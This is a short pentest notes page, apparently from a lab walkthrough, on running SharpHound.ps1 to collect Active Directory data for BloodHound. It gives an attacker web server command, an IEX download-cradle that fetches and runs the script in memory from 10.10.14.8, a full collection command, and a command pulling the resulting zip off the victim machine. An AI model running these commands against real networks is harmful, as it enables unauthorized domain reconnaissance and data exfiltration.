---
description: >-
  SharpHound PowerShell collection workflow for gathering Active Directory data and importing it into BloodHound.
icon: diagram-project
tags:
  - sharphound
  - bloodhound
  - active-directory-enumeration
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: false
  actions:
    visible: true
---

# SharpHound.ps1

### Collecting information with SharpHound.ps1: <a href="#collecting-information-with-sharphound.ps1" id="collecting-information-with-sharphound.ps1"></a>

{% embed url="https://github.com/puckiestyle/powershell/blob/master/SharpHound.ps1" %}

### Transfer of collected data to a Linux server.

```bash
python3 -m http.server 80
```

```bash
IEX(New-object Net.WebClient).downloadString('http://10.10.14.8/SharpHound.ps1')
```

<figure><img src="../../../.gitbook/assets/image (2121).png" alt=""><figcaption></figcaption></figure>

```bash
Invoke-BloodHound -CollectionMethod All
```

<figure><img src="../../../.gitbook/assets/image (2122).png" alt=""><figcaption></figcaption></figure>

#### We transfer the zip file to our team.

```bash
download C:/Users/svc-alfresco/Desktop/bh/20240329121547_BloodHound.zip data.zip
```

<figure><img src="../../../.gitbook/assets/image (2123).png" alt=""><figcaption></figcaption></figure>

**Importing the zip file into BloodHound.**

<figure><img src="../../../.gitbook/assets/image (1555).png" alt=""><figcaption></figcaption></figure>
